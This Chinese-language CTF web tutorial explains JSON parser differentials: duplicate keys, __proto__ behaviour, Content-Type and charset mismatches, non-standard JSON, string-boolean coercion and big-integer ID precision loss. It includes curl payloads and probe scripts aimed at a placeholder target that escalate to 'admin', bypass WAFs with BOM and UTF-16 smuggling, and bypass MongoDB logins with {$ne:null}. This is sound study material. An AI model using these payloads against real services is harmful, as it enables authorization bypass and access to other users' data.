---
title: CTF Web - JSON 解析器差异与重复键/类型混淆
categories: ["web"]
topics:
  - 重复键与前后端取值差异
  - __proto__/constructor 在不同解析器中的行为
  - Content-Type 与中间件解析错配
  - JSON5/jsonc/HJSON 与 NaN/Infinity 接受差异
  - 布尔与数值强制转换（"false" 为真）
  - 大整数精度丢失与 ID 越权
signals:
  - "duplicate key"
  - "__proto__"
  - "application/json; charset="
  - "9007199254740993"
  - "NaN / Infinity"
  - "consumes / MappingJackson2HttpMessageConverter"
load_when: 接口只收 JSON、前端校验在后端解析器上不成立，出现重复键、类型强制、大整数 ID、非标准 JSON 或 Content-Type 混用时加载。
---
# JSON 解析器差异与重复键/类型混淆

> **适用版本**: Node 20（`JSON.parse`/`express.json`/`qs`）、Python 3.11（`json`/FastAPI）、Java 17（Jackson 2.15+/Spring 6）、Go 1.22（`encoding/json`）、PHP 8.2（`json_decode`）、JSON5 2.2
> **最后更新**: 2026-12-06
> **覆盖**: 重复键覆盖顺序、`__proto__`/`constructor` 行为差异、Content-Type 与中间件解析错配、非标准 JSON 接受度、布尔与数值强制、大整数精度、落到 Mongo/Jackson 的后果
> **参考**: 见文末「参考来源」

**目录**：[识别与 Triage](#识别与-triage) · [核心知识点](#核心知识点) · [攻击链与解题流程](#攻击链与解题流程) · [常见变体与绕过](#常见变体与绕过) · [工具与脚本模板](#工具与脚本模板) · [易错点与验证](#易错点与验证) · [进阶方向](#进阶方向) · [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

- 接口只接受 JSON（`Content-Type: application/json`），而校验在前端或网关做，后端拿到的是「已解析对象」。
- 参数名看起来像业务字段（`role`、`isAdmin`、`price`、`id`、`balance`），且能出现在多个位置（query/body/header）。
- 服务端返回的 JSON 里 `id` 是长数字（`9007199254740993` 量级）或雪花 ID——JS 侧必然掉精度。
- 报错是解析器而非业务：「`Unexpected token`」「`JSON parse error`」「`Cannot deserialize value of type boolean`」。
- 后端是 Node + `qs`/`lodash.merge`，或 Java + Jackson，或 Python + `json` ——三者的宽松程度完全不同。
- 存在 `__proto__`、`constructor`、`prototype` 这类键时被静默忽略或 500，说明解析器对它们有特殊处理。

### 5 分钟检查清单

```bash
T=http://target/api
# 1) 重复键：前端/网关取第一个、后端取最后一个？（比较响应里的回显字段）
curl -sS "$T" -H 'Content-Type: application/json' -d '{"role":"user","role":"admin"}'
# 2) 类型强制：字符串 "false"/"0" 是否被当作真
curl -sS "$T" -H 'Content-Type: application/json' -d '{"isAdmin":"false","disabled":"0"}'
# 3) 大整数精度：把 id 改成不可表示的值
curl -sS "$T/user/9007199254740993"; curl -sS "$T/user/9007199254740992"
# 4) Content-Type 混用：声明 JSON 但 body 是 form / 声明 form 但 body 是 JSON
curl -sS -X POST "$T" -H 'Content-Type: application/json' -d 'id=1&role=admin'
curl -sS -X POST "$T" -H 'Content-Type: application/x-www-form-urlencoded' -d '{"role":"admin"}'
# 5) charset 走私与 BOM
curl -sS -X POST "$T" -H 'Content-Type: application/json; charset=utf-16' --data-binary @u16.json
printf '\xEF\xBB\xBF{"role":"admin"}' | curl -sS -X POST "$T" -H 'Content-Type: application/json' --data-binary @-
```

### 现象与推断

| 现象 | 推断 |
| --- | --- |
| 提交两个同名键，返回其中一个 | 解析器「后者覆盖」，但校验可能发生在覆盖之前 |
| `"false"` 被当成真值 | Python `bool("false")`=True、PHP `(bool)"false"`=true |
| `9007199254740993` 变成 `...992` | 中间层用 JS Number 处理过（丢精度） |
| 声明 JSON 却按 form 解析成功 | 中间件 `type` 匹配宽松，存在二次解析差 |
| 加 BOM 后 400，去掉就 200 | 解析器不 strip BOM，或 WAF 与后端不一致 |
| `__proto__` 请求导致进程卡死 | 旧版 `qs`（CVE-2022-24999） |
| 400 报 `Cannot deserialize value of type 'boolean'` | Jackson 严格类型，不接受 `"false"`→boolean |

## 核心知识点

### 重复键：语法合法，语义未定义

RFC 8259 只说「名字 SHOULD 唯一」，**未规定重复时怎么办**。实测主流实现都是「后者覆盖前者」（`JSON.parse`、Python `json`、Jackson、Go、`json_decode`），但危险不在这里，而在**校验与取值发生在不同层**：

- 网关/WAF/日志取**第一个**键做校验，业务代码反序列化到对象后是**最后一个**值。
- 有的实现先 `Object.keys()` 去重再校验，再交给 `JSON.parse`——两次解析顺序不同。
- Java 侧若显式开启 `JsonParser.Feature.STRICT_DUPLICATE_DETECTION`，重复键会直接抛异常（可作为「目标是否严格」的探针）。

### `__proto__` / `constructor` / `prototype` 的差异

```js
const o = JSON.parse('{"__proto__":{"a":1}}');   // o 有 own property __proto__，原型未被污染
o.a;                                             // undefined
JSON.parse('{"constructor":{"prototype":{"x":1}}}');  // 纯数据，除非被 merge
```

- **`JSON.parse`**：不调用任何 setter，`__proto__` 只是一个普通 own 键——单独用它打不动原型。
- **`lodash.merge` / `_.defaultsDeep` / `qs`**：递归赋值时走 `obj[key]` 语义，遇到 `__proto__` 直接改原型——这才是污染入口（细节见 `knowledge\web-prototype-pollution-server.md`）。
- **`qs`（Express 的 query 解析器）**：`qs < 6.10.3` 在解析 `__proto__` 时会让 Node 进程挂起（**CVE-2022-24999**，Express `< 4.17.3` 受影响），是 DoS 而非污染。
- **`express.json`**：用 `JSON.parse`，本身不污染；但若业务把 `req.body` 传给 `merge`，链条就接上了。
- **`fast-json-stringify`**：按 schema 序列化，schema 外字段默认丢弃——表现为「注入字段消失」而不是污染（`additionalProperties`/`patternProperties` 打开时行为需实测）。

**判定口诀**：看它「赋值」还是「解析」。解析器只造数据；能造漏洞的是后面那次递归合并。

### Content-Type 与中间件解析错配

- `express.json()` 默认只匹配 `application/json`（`body-parser` 的 `type` 默认 `application/json`），且 **`strict: true`** 只接受以 `{` 或 `[` 开头的 body——所以 `NaN`、裸字符串会被拒，但 body 里的重复键照样放行。
- 写成 `express.json({ type: ['application/json', 'application/*+json'] })` 或 `type: '*/*'` 时，`text/plain` 也会被 JSON 解析——攻击者可用 `text/plain` 绕过只检查 JSON 的 WAF。
- Spring MVC 的 `MappingJackson2HttpMessageConverter` 默认 `supportedMediaTypes` 含 `application/json` 与 `application/*+json`；`consumes` 不写就两类都收。**声明与消费不一致**是跨栈通用缺口。
- 「声明 A、内容 B」的二次解析差：网关按 `application/json` 跳过检查，后端 `consumes` 宽松、或用 `@RequestParam` 从 form 取值，body 里的 `id=1&role=admin` 依然生效。

### 非标准 JSON 的接受差异

| 输入 | `JSON.parse` | Python `json` | Go | Jackson（默认） | JSON5 |
| --- | --- | --- | --- | --- | --- |
| 尾逗号 `[1,2,]` | 拒 | 拒 | 拒 | 拒 | 收 |
| 单引号 | 拒 | 拒 | 拒 | 拒（可开 ALLOW_SINGLE_QUOTES） | 收 |
| 注释 `//` `/* */` | 拒 | 拒 | 拒 | 拒（可开 ALLOW_COMMENTS） | 收 |
| `NaN` / `Infinity` | 拒 | **收**（`allow_nan=True` 默认） | 拒 | 拒（可开 ALLOW_NON_NUMERIC_NUMBERS） | 收 |
| BOM 开头 | 拒 | 拒 | 拒 | 多数拒 | 收 |
| 大整数 | 丢精度 | 任意精度 | 按目标类型 | `BigInteger` 可保精度 | 丢精度 |

**Python 的 `json.loads('NaN')` 默认成功**，返回 `float('nan')`——这是「校验器看到 `null`、业务拿到 NaN」类绕过（`NaN != NaN`，比较全为假）的根源。

### 布尔与数值强制转换

- Python：`bool("false")` → **True**，`bool("0")` → True，只有 `""`、`0`、`None`、`[]` 为假。`int("1e3")` 报错，`float("1e3")` 正常。
- Java：`Boolean.parseBoolean("false")` → false（**任何非 `true` 字符串都是 false**）；但 `Boolean.getBoolean()` 读的是系统属性，返回 false——常被误用。
- PHP：`(bool)"false"` → true；`json_decode('{"a":0}')` 里 `0` 为假。
- JS：`!!"false"` → true；`Number("0x10")` → 16；`parseInt("08", 10)` vs `parseInt("08")`。
- 共同结论：**字符串 "false"/"0"/"null" 在多数栈上是真值**，只有 Jackson 这类强类型绑定会拒绝或转成 `false`。

### 大整数精度与 ID 越权

- IEEE-754 双精度能精确表示的最大整数是 `2^53-1 = 9007199254740991`；`9007199254740993` 会被圆成 `9007199254740992`——于是 `id=9007199254740993` 实际查询了 `...992` 的记录。
- 典型链条：前端/网关用 JS 处理 ID → 精度丢失 → 落库查询用了别的 ID → 越权或去重绕过（`/coupon/9007199254740993` 与 `...992` 视为同一张）。
- Java 侧：`Long.parseLong` 超 `9223372036854775807` 抛异常（可用作指纹）；Jackson 到 `long` 超界报 `Numeric value out of range`，到 `BigInteger` 正常。
- Go：`encoding/json` 解到 `float64` 同样丢精度（除非 `json.Number` 或 `UseNumber()`）。

### 落到数据库/反序列化的后果

- MongoDB：`{"$ne":null}`、`{"$gt":""}` 这类运算符键在 Express + `express.json`、直接把 `req.body` 当查询条件时直接生效（`{username: {$ne: null}, password: {$ne: null}}` 登录绕过）。
- 原型污染与 gadget 链的完整玩法见 `knowledge\web-prototype-pollution-server.md`，此处不重复。

## 攻击链与解题流程

### Step 1 定位解析边界：谁在解析、用什么

**目的**：确认「网关解析一次、应用再解析一次」的两段式结构，找到两次解析不一致的点。

**命令**：

```bash
curl -sS -D- http://target/api -H 'Content-Type: application/json' -d '{}'
curl -sS http://target/api -H 'Content-Type: text/plain' -d '{"a":1}' -o /dev/null -w '%{http_code}\n'
curl -sS http://target/api -H 'Content-Type: application/json; charset=utf-16' --data-binary @u16.bin -o /dev/null -w '%{http_code}\n'
```

**失败分支**：
- `text/plain` 直接 415——说明 `consumes` 严格，回到「同 Content-Type 内的语义差异」（重复键、类型强制）。
- 全部 400 且报解析错误——记录错误文案，它是栈指纹（`Unexpected token` = JS，`JSON parse error` = Jackson/Spring）。

### Step 2 重复键：把校验值和业务值分开

**目的**：让校验器看到 `"user"`、业务拿到 `"admin"`（或反过来）。

**命令**：

```bash
# 顺序 A：干净值在前
curl -sS http://target/api -H 'Content-Type: application/json' -d '{"role":"user","role":"admin"}'
# 顺序 B：干净值在后
curl -sS http://target/api -H 'Content-Type: application/json' -d '{"role":"admin","role":"user"}'
# 变体：大小写/转义后的同名键
curl -sS http://target/api -H 'Content-Type: application/json' -d '{"role":"user","\u0072ole":"admin"}'
```

**失败分支**：
- 两种顺序结果一致——该栈对重复键做了严格检测（`STRICT_DUPLICATE_DETECTION`），转 Step 3。
- 都返回 400 且提示「duplicate」——目标明确禁重键，去挖别的解析差异。

### Step 3 类型强制：字符串真值

**目的**：用 `"false"`/`"0"`/`"null"` 让布尔校验与业务判断分叉。

**命令**：

```bash
for v in '"false"' '"0"' '"null"' '0' 'false' '[]' '{}' '""'; do
  printf '%-8s ' "$v"
  curl -sS -o /dev/null -w '%{http_code}\n' http://target/api -H 'Content-Type: application/json' -d "{\"isAdmin\":$v}"
done
```

**失败分支**：
- 全部 400——强类型绑定（Jackson），转 Step 4 的大整数或 Step 5 的 charset。
- 全部 200 且行为一致——该字段不是安全边界，换 `price`/`balance`/`role` 这类数值或枚举字段。

### Step 4 大整数与 ID 精度

**目的**：用不可表示的大整数让「鉴权用的 ID」与「查询用的 ID」分叉。

**命令**：

```bash
for id in 9007199254740991 9007199254740992 9007199254740993 9223372036854775807 9223372036854775808; do
  printf '%-20s ' "$id"; curl -sS -o /dev/null -w '%{http_code} %{size_download}\n' "http://target/api/user/$id"; done
node -e 'for (const s of ["9007199254740992","9007199254740993"]) console.log(s, "->", JSON.parse(s), Number(s))'
```

**失败分支**：
- 两种 ID 返回同一份数据——确认是精度合并，直接测越权（换别人的 ID 的同精度邻值）。
- 超 `Long` 范围就 400——Java 栈，改用 `9223372036854775807` 的邻值。

### Step 5 非标准 JSON 与 charset：绕过前置校验

**目的**：让前置校验器解析失败/解析成无害值，而后端解析成功。

**命令**：

```bash
python3 - <<'PY' > nan.json
import json; print(json.dumps({"role": "admin", "n": float("nan")}))   # Python 能读，JS 不能
PY
curl -sS -o /dev/null -w 'nan  %{http_code}\n' http://target/api -H 'Content-Type: application/json' --data-binary @nan.json
python3 -c "print('{\"role\":\"admin\"}'.encode('utf-16'))" > u16.json
curl -sS -o /dev/null -w 'u16  %{http_code}\n' http://target/api -H 'Content-Type: application/json; charset=utf-16' --data-binary @u16.json
printf '\xEF\xBB\xBF{"role":"admin"}' > bom.json
curl -sS -o /dev/null -w 'bom  %{http_code}\n' http://target/api -H 'Content-Type: application/json' --data-binary @bom.json
```

**失败分支**：
- 三者全 400——后端与网关用同一解析器，无差异可用；转业务层（重复键覆盖 + 默认值）。
- 只有 BOM 过——说明后端 strip BOM 且网关不 strip，可继续用 BOM 做「前缀隐藏」。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| 重复键（后者覆盖） | 校验与取值分层 | `{"role":"user","role":"admin"}`，两个顺序都试 |
| 转义同名键 | 只做字符串级黑名单 | `{"role":"user","\u0072ole":"admin"}` |
| `__proto__` 单打 | 解析器只造数据 | 需配合 `merge` 才污染，见原型污染文 |
| `constructor.prototype` 链 | lodash `merge`/`defaultsDeep` | 递归合并时改原型 |
| 声明 JSON 发 form | `consumes` 宽松或 `type:'*/*'` | 网关跳过检查、后端按 form 取值 |
| `text/plain` + JSON body | 中间件 `type` 白名单过宽 | 绕过只查 `application/json` 的规则 |
| `"false"` 当布尔 | Python/PHP 弱类型 | `bool("false")`=True |
| 大整数 ID 精度 | 中间层用 JS Number | `...993` → `...992` 越权 |
| `NaN`/`Infinity` | Python `json`、JSON5/jsonc | `NaN != NaN`，比较全假 |
| 尾逗号/单引号/注释 | JSON5/jsonc/HJSON 解析器 | JS `JSON.parse` 一定拒 |
| BOM 前缀 | 后端 strip、网关不 strip | 隐蔽前缀绕过关键字检查 |

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 | 备注 |
| --- | --- | --- | --- |
| python3 | 3.11+ | 生成 NaN/UTF-16/BOM 变体并本地比对解析差异 | `json.loads` 默认 `allow_nan=True` |
| node | 20+ | 对比 `JSON.parse` 与 `JSON5` | 需 `npm i json5` |
| curl | 8.4+ | `--data-binary` 保真发送（不使用 `-d @-` 的换行转换） | 二进制 body 必须用 `--data-binary` |
| jq | 1.7+ | 观察重复键被谁覆盖（`jq` 取最后一个） | `jq -c` 便于 diff |
| Burp / Repeater | 2024+ | 手工改单字节、观察网关与应用差异 | 关掉自动规范化 |

### 脚本 1：本地解析器差异矩阵

```python
#!/usr/bin/env python3
# json_matrix.py "<json string>"  —— 看哪些栈会接受、哪些会报错
import json, subprocess, sys
CASES = {
    "dup-key":        '{"role":"user","role":"admin"}',
    "single-quote":   "{'role':'admin'}",
    "trailing-comma": '{"role":"admin",}',
    "comment":        '{"role":"admin"/*x*/}',
    "nan":            '{"n":NaN}',
    "infinity":       '{"n":Infinity}',
    "bigint":         '{"id":9007199254740993}',
    "bom":            '\ufeff{"role":"admin"}',
}
def py(s):
    try: return f"ok {json.loads(s)}"
    except Exception as e: return f"ERR {type(e).__name__}"
def node(s):
    js = "let d='';process.stdin.on('data',c=>d+=c).on('end',()=>{try{console.log('ok',JSON.stringify(JSON.parse(d)))}catch(e){console.log('ERR',e.name)}})"
    return subprocess.run(["node", "-e", js], input=s.encode(), capture_output=True).stdout.decode().strip()
for k, v in CASES.items():
    print(f"{k:15s} py={py(v):30s} node={node(v)}")
```

### 脚本 2：重复键与类型强制探测

```bash
#!/usr/bin/env bash
# json_probe.sh <url> <field>
U="${1:-http://127.0.0.1/api}"; F="${2:-role}"
p(){ printf '%-28s %s\n' "$1" "$(curl -sS -o /dev/null -w '%{http_code} %{size_download}' -X POST "$U" -H 'Content-Type: application/json' --data-binary "$2")"; }
p "dup:clean-first"  "{\"$F\":\"user\",\"$F\":\"admin\"}"
p "dup:clean-last"   "{\"$F\":\"admin\",\"$F\":\"user\"}"
p "escaped-dup"      "{\"$F\":\"user\",\"\\u0072ole\":\"admin\"}"
p "bool-string"      "{\"$F\":\"false\"}"
p "bool-zero"        "{\"$F\":\"0\"}"
p "bool-null-str"    "{\"$F\":\"null\"}"
p "array-wrap"       "{\"$F\":[\"user\"]}"
p "nested-object"    "{\"$F\":{\"$F\":\"admin\"}}"
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 以为 `JSON.parse` 会被 `__proto__` 污染 | 本地测 `o.a` 为 undefined | `node -e 'const o=JSON.parse("{\"__proto__\":{\"a\":1}}");console.log(o.a)'` |
| 只试一种重复键顺序 | 结论「无差异」 | 两个顺序 + 转义键各发一次 |
| 用 `curl -d @file` 发二进制 | 换行被改写、UTF-16 变乱码 | 必须 `--data-binary @file` |
| 把 `"false"` 当假值 | 本地 Python 判为真 | `python3 -c 'print(bool("false"))'` |
| 忽略 `strict: true` | `express.json` 拒绝 `NaN` 后误判「不支持」 | 换 `{"n":null}` 或裸数组试 |
| 直接对比 200/403 不看长度 | 「过了」其实是静默丢弃 | 同时记录 `size_download` |
| 大整数只在 JS 里试 | 后端 Python 完全正常 | 前后端分别验证：JS `Number()` vs Python `int()` |
| 忘记 Content-Type 的 `+json` 后缀 | `application/vnd.api+json` 被 415 | 试 `application/json`、`*+json`、`text/plain` 三档 |

## 进阶方向

1. **两段解析器指纹化**：构造 8 种非标准 JSON，用「网关拦/不拦 × 应用收/不收」生成 4 位指纹，反推中间件组合。
2. **精度邻值枚举**：把目标 ID 的 `2^53` 邻值批量扫一遍，找「不同 ID 同响应」的合并点，直接转越权。
3. **schema 级审计**：搜 `additionalProperties`、`@JsonIgnoreProperties`、`FAIL_ON_UNKNOWN_PROPERTIES=false`，找「字段被静默丢弃」的假过滤。
4. **JSON 反序列化 gadget**：从解析差异走向 `ObjectMapper` 多态（`@JsonTypeInfo`）与 Node 的 `merge` gadget 链。

## 参考来源

- RFC 8259：JSON 数据交换格式（成员名「SHOULD 唯一」，重复键未定义）— https://www.rfc-editor.org/rfc/rfc8259.html（访问于 2026-12-06）
- MDN `JSON.parse`（不接受注释/尾逗号/单引号/NaN）— https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/JSON/parse（访问于 2026-12-06）
- Python `json` 模块文档（`allow_nan` 默认 True、`parse_constant`）— https://docs.python.org/3/library/json.html（访问于 2026-12-06）
- Go `encoding/json`（`UseNumber`、`float64` 精度）— https://pkg.go.dev/encoding/json（访问于 2026-12-06）
- Express 4 `express.json()` 选项（`type`/`strict`/`verify`）— https://expressjs.com/en/4x/api.html（访问于 2026-12-06）
- JSON5 规范（注释、尾逗号、单引号、NaN/Infinity）— https://json5.org/（访问于 2026-12-06）
- Jackson `StreamReadConstraints`（嵌套/长度/数字长度限制，2.15+）— https://javadoc.io/doc/com.fasterxml.jackson.core/jackson-core/latest/com/fasterxml/jackson/core/StreamReadConstraints.html（访问于 2026-12-06）
- CVE-2022-24999：`qs`<6.10.3 / Express<4.17.3 的 `__proto__` 解析导致进程挂起 — https://nvd.nist.gov/vuln/detail/CVE-2022-24999（访问于 2026-12-06）

<!-- 边界：原型污染与 gadget 链见 web-prototype-pollution-server.md；重复参数的默认取值见 web-http-parameter-pollution.md；本文只做解析器语义差异。 -->
